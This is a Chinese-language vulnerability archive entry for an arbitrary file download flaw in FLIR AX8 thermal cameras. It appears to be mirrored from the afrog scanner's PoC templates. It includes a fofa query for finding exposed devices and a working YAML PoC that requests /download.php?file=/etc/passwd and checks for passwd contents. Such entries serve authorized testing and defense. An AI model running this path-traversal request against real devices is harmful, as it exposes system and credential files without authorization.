---
title: 'flix-ax8-download-read-file: FLIR-AX8 download.php 任意文件下载'
cve: ''
severity: 高危
type: ''
vendor: ''
product: FLIR AX8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/flix-ax8-download-read-file.yaml
biupoc_url: https://poc.biu.life/ti/wjsk6hqpdl1X-DWb6va_Dzfc5qWzHG-TwdHekxp9ICbMAq1o5THTkCu4DOk5CBwyxzNPHv7GOi18mD1yCDPJWQuYqF-q_AnRELXgxMiSFrejwY0RdIhZ
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/FLIR-AX8-download.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD.md
- https://github.com/adysec/POC/blob/main/wpoc/FLIR/FLIR-AX8%E7%83%AD%E6%88%90%E5%83%8F%E4%BB%AAdownload.php%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://juejin.cn/post/6961370156484263972
- https://www.cnblogs.com/thelostworld/p/14766073.html
- https://blog.csdn.net/BeWorthyOf/article/details/121401980
- https://github.com/1derian/pocsuite3_POC/blob/main/FLIR-AX8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD.py
- https://cloud.tencent.com/developer/article/2396212
- https://www.exploit-db.com/exploits/45597
- https://neroteam.com/blog/flir-ax8-vulnerability-report
- https://www.zeroscience.mk/advisories/ZSL-2018-5493.html
---

# flix-ax8-download-read-file: FLIR-AX8 download.php 任意文件下载

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wjsk6hqpdl1X-DWb6va_Dzfc5qWzHG-TwdHekxp9ICbMAq1o5THTkCu4DOk5CBwyxzNPHv7GOi18mD1yCDPJWQuYqF-q_AnRELXgxMiSFrejwY0RdIhZ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：FLIR AX8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FLIR-AX8 download.php文件过滤不全 存在任意文件下载漏洞fofa: app="FLIR-FLIR-AX8"

## PoC

```yaml
id: flix-ax8-download-read-file

info:
  name: FLIR-AX8 download.php 任意文件下载
  author: zan8in
  severity: high
  description: |
    FLIR-AX8 download.php文件过滤不全 存在任意文件下载漏洞
    fofa: app="FLIR-FLIR-AX8"
  tags: flir,ax8,download,read-file
  created: 2023/11/14

rules:
  r0:
    request:
      method: GET
      path: /download.php?file=/etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_flix-ax8-download-read-file-flir-ax8-download-php-任意文件下载.yaml`](../../pocs/2025/2025_flix-ax8-download-read-file-flir-ax8-download-php-任意文件下载.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/flix-ax8-download-read-file.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/FLIR-AX8-download.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD.md
- https://github.com/adysec/POC/blob/main/wpoc/FLIR/FLIR-AX8%E7%83%AD%E6%88%90%E5%83%8F%E4%BB%AAdownload.php%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://juejin.cn/post/6961370156484263972
- https://www.cnblogs.com/thelostworld/p/14766073.html
- https://blog.csdn.net/BeWorthyOf/article/details/121401980
- https://github.com/1derian/pocsuite3_POC/blob/main/FLIR-AX8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD.py
- https://cloud.tencent.com/developer/article/2396212
- https://www.exploit-db.com/exploits/45597
- https://neroteam.com/blog/flir-ax8-vulnerability-report
- https://www.zeroscience.mk/advisories/ZSL-2018-5493.html
